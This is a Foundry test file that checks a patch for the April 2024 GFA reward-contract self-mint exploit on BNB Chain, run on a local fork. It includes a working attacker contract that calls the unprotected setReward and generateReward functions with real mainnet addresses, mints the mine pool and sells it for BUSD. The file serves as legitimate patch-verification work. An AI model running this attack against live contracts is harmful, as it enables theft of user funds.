// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the GFA (Apr 2024) permissionless Reward.setReward() self-mint.
//
// The fix (patch/fix.diff): Reward's state-changing functions (init, setReward,
// generateReward, releaseCoin) get an `onlyToken` modifier, so only the GFA token that
// created the Reward can write its books. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-04-GFA_exp --match-path test/GFA_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IRouterMin {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IReward {
    function init(uint256 mineDaliyRatio, uint256 decimals, address mainPair) external;
    function setReward(address rewardSender, uint256 amount, uint256 remain, uint256 price) external;
    function generateReward(uint256 coinPrice) external;
    function releaseCoin(address sender) external returns (uint256);
    function getWaitReleaseCoin(address sender) external view returns (uint256);
    function getRewardAddressList() external view returns (address[] memory);
    function getTotalRemainCnt() external view returns (uint256);
}

IERC20Min constant BUSD = IERC20Min(0x55d398326f99059fF775485246999027B3197955);
IERC20Min constant GFA = IERC20Min(0x278ce7151Bfd1b035e8Bc99e15b4d9773969D4eD);
IRouterMin constant ROUTER = IRouterMin(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IReward constant REWARD = IReward(0xbCbCb0e7E28414e084c4a40C1cCC30B75629a7DE);
address constant PAIR = 0x875AC38Bc56E2c6FBEDa4354Ac085CB94d0D2D2F;
address constant DISTRIBUTOR = 0xE83d8a3C45b77d95C850C00aca53A57cE9D49314;

function swapExact(address a, address b, uint256 amount, address to) {
    IERC20Min(a).approve(address(ROUTER), amount);
    address[] memory path = new address[](2);
    path[0] = a;
    path[1] = b;
    ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, to, block.timestamp);
}

/// The DeFiHackLabs attack from test/GFA_exp.sol (attack()), moved into its own
/// contract so it can run against both versions. Same calls, same constants.
contract GFAAttacker {
    function attack() external {
        BUSD.approve(address(ROUTER), type(uint256).max);
        swapExact(address(BUSD), address(GFA), 30 ether, address(this));
        address(REWARD).call(
            abi.encodeWithSelector(bytes4(0x5f7938f1), address(this), 400_000_000 * 1e18, 40_000_000 * 1e18, 12_222)
        );
        address(REWARD).call(abi.encodeWithSelector(bytes4(0x3890ec92), 100));
        GFA.transfer(address(GFA), 10_000);
        swapExact(address(GFA), address(BUSD), GFA.balanceOf(address(this)), address(this));
    }
}

contract GFAPatchTest is Test {
    uint256 constant SEED = 30 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xbcbcb0e7e28414e084c4a40c1ccc30b75629a7de.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 37_857_763);
        vm.label(address(REWARD), "Reward");
        vm.label(address(GFA), "GFA");
        vm.label(DISTRIBUTOR, "TokenDistributor");
    }

    function _applyPatch() internal {
        vm.etch(address(REWARD), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attack() internal returns (GFAAttacker attacker) {
        attacker = new GFAAttacker{salt: bytes32(uint256(0x6fa))}();
        deal(address(BUSD), address(attacker), SEED);
        attacker.attack();
    }

    /// Control: on the original Reward the attack mints the mine pool and sells it.
    function test_vulnerable_exploitDrainsMinePool() public {
        uint256 poolBefore = GFA.balanceOf(DISTRIBUTOR);
        uint256 pairBusdBefore = BUSD.balanceOf(PAIR);
        GFAAttacker attacker = _attack();
        uint256 got = BUSD.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: mine pool before (GFA)", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: mine pool after (GFA)", GFA.balanceOf(DISTRIBUTOR), 18);
        emit log_named_decimal_uint("vulnerable: attacker BUSD after", got, 18);
        emit log_named_decimal_uint("vulnerable: pair BUSD lost", pairBusdBefore - BUSD.balanceOf(PAIR), 18);
        assertEq(GFA.balanceOf(DISTRIBUTOR), 0, "mine pool minted to the attacker");
        assertGt(got, SEED + 14_000 ether, "attacker profits > 14,000 BUSD");
    }

    /// Patched: the same attack fabricates no reward, mints nothing and loses money.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = GFA.balanceOf(DISTRIBUTOR);
        uint256 pairBusdBefore = BUSD.balanceOf(PAIR);
        uint256 remainBefore = REWARD.getTotalRemainCnt();
        GFAAttacker attacker = _attack();
        uint256 got = BUSD.balanceOf(address(attacker));
        emit log_named_decimal_uint("patched: mine pool before (GFA)", poolBefore, 18);
        emit log_named_decimal_uint("patched: mine pool after (GFA)", GFA.balanceOf(DISTRIBUTOR), 18);
        emit log_named_decimal_uint("patched: attacker BUSD after (seed 30)", got, 18);
        emit log_named_decimal_uint("patched: pair BUSD before", pairBusdBefore, 18);
        emit log_named_decimal_uint("patched: pair BUSD after", BUSD.balanceOf(PAIR), 18);
        assertEq(GFA.balanceOf(DISTRIBUTOR), poolBefore, "mine pool untouched");
        assertEq(REWARD.getWaitReleaseCoin(address(attacker)), 0, "no fabricated waitRelease");
        assertEq(REWARD.getTotalRemainCnt(), remainBefore, "no fabricated remain");
        assertLt(got, SEED, "attacker does not profit");
        assertGe(BUSD.balanceOf(PAIR), pairBusdBefore, "pool BUSD not drained");
    }

    /// Patched: every mutating Reward function rejects callers other than the token.
    function test_patched_directCallsRevert() public {
        _applyPatch();
        address eve = makeAddr("eve");
        vm.startPrank(eve);
        vm.expectRevert("Reward: caller is not the token");
        REWARD.setReward(eve, 400_000_000 ether, 40_000_000 ether, 12_222);
        vm.expectRevert("Reward: caller is not the token");
        REWARD.generateReward(100);
        vm.expectRevert("Reward: caller is not the token");
        REWARD.releaseCoin(eve);
        vm.expectRevert("Reward: caller is not the token");
        REWARD.init(100, 18, eve);
        vm.stopPrank();
    }

    /// Patched: the honest pawn -> mine -> claim flow still works through the token.
    function test_patched_pawnMineAndClaimStillWork() public {
        _applyPatch();
        // anvil_state.json only holds the slots the original attack read. The token's
        // `_pawnMineMul` (slot 9, right after `releaseAmount` = 10000 in slot 8) was never
        // read, so it loads as 0. It has no setter, so on chain it is still the
        // initializer value 150; restore it so a pawn records a non-zero `remain`.
        assertEq(uint256(vm.load(address(GFA), bytes32(uint256(8)))), 10_000, "slot 8 = releaseAmount");
        vm.store(address(GFA), bytes32(uint256(9)), bytes32(uint256(150)));
        address alice = makeAddr("alice");
        deal(address(BUSD), alice, 1_000 ether);

        // Buy GFA (buys add to the daily pawn volume), then pawn some of it by
        // sending it to the token: the token calls reward.setReward() for alice.
        vm.startPrank(alice);
        BUSD.approve(address(ROUTER), type(uint256).max);
        swapExact(address(BUSD), address(GFA), 1_000 ether, alice);
        uint256 bought = GFA.balanceOf(alice);
        uint256 pawn = bought / 10;
        GFA.transfer(address(GFA), pawn);
        vm.stopPrank();
        address[] memory keys = REWARD.getRewardAddressList();
        assertEq(keys[keys.length - 1], alice, "token registered alice's pawn");
        emit log_named_decimal_uint("honest: GFA bought", bought, 18);
        emit log_named_decimal_uint("honest: GFA pawned", pawn, 18);

        // A day later the next pool trade makes the token run generateReward().
        vm.warp(block.timestamp + 1 days + 1);
        address bob = makeAddr("bob");
        deal(address(BUSD), bob, 10 ether);
        vm.startPrank(bob);
        swapExact(address(BUSD), address(GFA), 10 ether, bob);
        vm.stopPrank();
        uint256 owed = REWARD.getWaitReleaseCoin(alice);
        emit log_named_decimal_uint("honest: alice waitRelease after mining", owed, 18);
        assertGt(owed, 0, "token matured alice's reward");

        // Claim: the 10,000-wei transfer makes the token call releaseCoin() and pay out.
        uint256 poolBefore = GFA.balanceOf(DISTRIBUTOR);
        uint256 aliceBefore = GFA.balanceOf(alice);
        vm.prank(alice);
        GFA.transfer(address(GFA), 10_000);
        assertEq(GFA.balanceOf(alice), aliceBefore + owed - 10_000, "alice paid her reward");
        assertEq(GFA.balanceOf(DISTRIBUTOR), poolBefore - owed, "paid from the mine pool");
        assertEq(REWARD.getWaitReleaseCoin(alice), 0, "claim cleared");
    }
}
